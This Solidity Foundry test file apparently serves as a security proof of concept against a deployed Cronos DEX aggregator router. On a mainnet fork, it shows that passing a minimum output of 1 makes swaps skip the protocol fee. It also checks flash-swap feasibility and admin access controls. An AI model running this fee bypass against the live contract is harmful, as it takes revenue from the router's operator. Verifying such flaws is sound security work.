// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

import {Test} from "forge-std/Test.sol";
import {console2} from "forge-std/console2.sol";

interface IERC20W {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
}
interface IVVSPair {
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
    function token0() external view returns (address);
    function token1() external view returns (address);
}

interface IWolfRouter {
    function owner() external view returns (address);
    function Fee() external view returns (uint256);
    function Counter() external view returns (uint256);
    function FeeCollector() external view returns (address);
    function WETH() external view returns (address);
    function version() external pure returns (string memory);
    struct SwapPart { address dex; uint8 dataType; address[] path; bytes data; }
    struct SwapSplit { uint256 amountIn; uint256 amountOut; SwapPart[] parts; }
    struct SwapRequest { uint256 amountInTotal; uint256 amountOutTotal; uint256 deadline; address to; bool exactIn; SwapSplit[] splits; }
    function swap(SwapRequest calldata request) external payable;
    function setFee(uint256) external;
    function setFeeCollector(address) external;
    function withdrawAll() external;
    function withdrawPartial(address, uint256) external;
    function updateCode(address) external;
    function initialize() external;
}

interface IRegistry { function isActive(address) external view returns (bool); }

contract WolfFreshTest is Test {
    uint256 constant PIN = 114_734_659;
    IWolfRouter constant ROUTER = IWolfRouter(0xeC68090566397DCC37e54B30Cc264B2d68CF0489);
    IERC20W constant WCRO = IERC20W(0x5C7F8A570d578ED84E63fdFA7b1eE72dEae1AE23);
    IERC20W constant USDC = IERC20W(0xc21223249CA28397B4B6541dfFaEcC539BfF0c59);
    address constant VVS = 0x145863Eb42Cf62847A6Ca784e6416C1682b1b2Ae;
    address constant FEE_COLLECTOR = 0x580837BF30d5E3eC24C409887e809FFD11EF4bed;
    address constant VVS_PAIR = 0xe61Db569E231B3f5530168Aa2C9D50246525b6d6;
    uint256 constant FLASH_REPAY = 100.31 ether;
    IRegistry constant REGISTRY = IRegistry(0xD4ee1B06A0C90B33ccd924Eb5020322eFd87271F);
    address user = address(0xB0B);

    function setUp() public {
        vm.createSelectFork(vm.envString("FORK_RPC_URL"), PIN);
        vm.deal(user, 100_000 ether);
    }

    function _req(uint256 amountIn, uint256 amountOutTotal) internal view returns (IWolfRouter.SwapRequest memory req) {
        IWolfRouter.SwapPart[] memory parts = new IWolfRouter.SwapPart[](1);
        address[] memory path = new address[](2);
        path[0] = address(WCRO);
        path[1] = address(USDC);
        parts[0] = IWolfRouter.SwapPart({dex: VVS, dataType: 2, path: path, data: hex""});
        IWolfRouter.SwapSplit[] memory splits = new IWolfRouter.SwapSplit[](1);
        splits[0] = IWolfRouter.SwapSplit({amountIn: amountIn, amountOut: amountOutTotal, parts: parts});
        req = IWolfRouter.SwapRequest({
            amountInTotal: amountIn,
            amountOutTotal: amountOutTotal,
            deadline: block.timestamp + 1000,
            to: user,
            exactIn: true,
            splits: splits
        });
    }

    function test_live_state() public {
        console2.log("pin", block.number);
        console2.log("version", ROUTER.version());
        console2.log("Fee", ROUTER.Fee());
        console2.log("FeeCollector", ROUTER.FeeCollector());
        console2.log("owner", ROUTER.owner());
        console2.log("WETH", ROUTER.WETH());
        console2.log("Counter", ROUTER.Counter());
        console2.log("router CRO", address(ROUTER).balance);
        console2.log("feeCollector CRO", FEE_COLLECTOR.balance);
        console2.log("registry active attacker", REGISTRY.isActive(user));
        assertEq(ROUTER.Fee(), 50);
        assertEq(ROUTER.FeeCollector(), FEE_COLLECTOR);
        assertEq(ROUTER.owner(), 0xFbfF4df52bD43D7AbC1fD9c5a9A29b856c4866c5);
        assertEq(ROUTER.version(), "0.1.24");
        assertFalse(REGISTRY.isActive(user));
    }

    function test_feeBypass_fresh() public {
        uint256 amtIn = 100 ether;
        // honest: min-out set at 3.0 USDC (passes since actual ~3.137 USDC)
        vm.startPrank(user);
        uint256 u0 = USDC.balanceOf(user);
        uint256 f0 = USDC.balanceOf(FEE_COLLECTOR);
        uint256 g0 = gasleft();
        (bool ok1, bytes memory e1) = address(ROUTER).call{value: amtIn}(abi.encodeCall(IWolfRouter.swap, (_req(amtIn, 3_000_000))));
        uint256 g1 = gasleft();
        require(ok1, string(e1));
        uint256 honestOut = USDC.balanceOf(user) - u0;
        uint256 honestFee = USDC.balanceOf(FEE_COLLECTOR) - f0;

        uint256 u1 = USDC.balanceOf(user);
        uint256 f1 = USDC.balanceOf(FEE_COLLECTOR);
        (bool ok2, bytes memory e2) = address(ROUTER).call{value: amtIn}(abi.encodeCall(IWolfRouter.swap, (_req(amtIn, 1))));
        uint256 g2 = gasleft();
        require(ok2, string(e2));
        uint256 bypassOut = USDC.balanceOf(user) - u1;
        uint256 bypassFee = USDC.balanceOf(FEE_COLLECTOR) - f1;
        vm.stopPrank();
        console2.log("honestOut", honestOut);
        console2.log("honestFee", honestFee);
        console2.log("bypassOut", bypassOut);
        console2.log("bypassFee", bypassFee);
        console2.log("gain vs honest", bypassOut - honestOut);
        console2.log("gas honest", g0 - g1);
        console2.log("gas bypass", g1 - g2);
        assertEq(honestFee, 15_000);
        assertEq(bypassFee, 0);
        // gross output differs by <= ~10 micro-USDC due to first swap moving VVS reserves
        assertApproxEqAbs(bypassOut - honestOut, 15_000, 50);
        assertApproxEqAbs(bypassOut, honestOut + honestFee, 50);
        assertGt(honestOut, 3_000_000);
    }

    function test_negative_controls() public {
        // expired deadline reverts
        vm.startPrank(user);
        IWolfRouter.SwapRequest memory r = _req(1 ether, 1);
        r.deadline = block.timestamp - 1;
        (bool okExpired,) = address(ROUTER).call{value: 1 ether}(abi.encodeCall(IWolfRouter.swap, (r)));
        assertFalse(okExpired);
        // min-out impossible reverts
        (bool okMin,) = address(ROUTER).call{value: 1 ether}(abi.encodeCall(IWolfRouter.swap, (_req(1 ether, 100_000_000))));
        assertFalse(okMin);
        // zero msg.value with amountIn reverts
        (bool okZero,) = address(ROUTER).call(abi.encodeCall(IWolfRouter.swap, (_req(1 ether, 1))));
        assertFalse(okZero);
        // admin functions gated
        vm.expectRevert(); ROUTER.setFee(0);
        vm.expectRevert(); ROUTER.setFeeCollector(user);
        vm.expectRevert(); ROUTER.withdrawAll();
        vm.expectRevert(); ROUTER.updateCode(user);
        vm.expectRevert(); ROUTER.initialize();
        vm.stopPrank();
    }

    function vvsCall(address sender, uint256 amount0, uint256 amount1, bytes calldata) external {
        require(msg.sender == VVS_PAIR, "only pair");
        require(sender == address(this), "bad sender");
        require(amount0 == 100 ether && amount1 == 0, "unexpected borrow");
        require(IERC20W(WCRO).transfer(VVS_PAIR, FLASH_REPAY), "repay failed");
    }

    function test_vvs_pair_flashswap_feasible() public {
        deal(address(WCRO), address(this), FLASH_REPAY - 100 ether);
        uint256 pairBefore = IERC20W(WCRO).balanceOf(VVS_PAIR);
        IVVSPair(VVS_PAIR).swap(100 ether, 0, address(this), hex"01");
        uint256 pairAfter = IERC20W(WCRO).balanceOf(VVS_PAIR);
        console2.log("VVS pair WCRO fee received", pairAfter - pairBefore);
        console2.log("borrower WCRO after", IERC20W(WCRO).balanceOf(address(this)));
        assertEq(pairAfter - pairBefore, FLASH_REPAY - 100 ether);
        assertEq(IERC20W(WCRO).balanceOf(address(this)), 0);
    }

    function test_swap_partner_v2_self_reported_fee() public {
        // pack exact-in route and partner V2 route verified in dossier; direct router swap already proves bypass.
        // 1 PACK exact-in route bypass with amountOutTotal=1 (PACK token address from dossier probe not in ABI? use only swap)
        // We test larger 1000 CRO bypass to quantify fee avoided at ~$31 notional.
        vm.startPrank(user);
        uint256 f0 = USDC.balanceOf(FEE_COLLECTOR);
        uint256 u0 = USDC.balanceOf(user);
        (bool ok,) = address(ROUTER).call{value: 1000 ether}(abi.encodeCall(IWolfRouter.swap, (_req(1000 ether, 1))));
        require(ok);
        uint256 out = USDC.balanceOf(user) - u0;
        uint256 fee = USDC.balanceOf(FEE_COLLECTOR) - f0;
        vm.stopPrank();
        console2.log("1000 CRO bypass out", out);
        console2.log("1000 CRO bypass fee", fee);
        assertEq(fee, 0);
    }
}
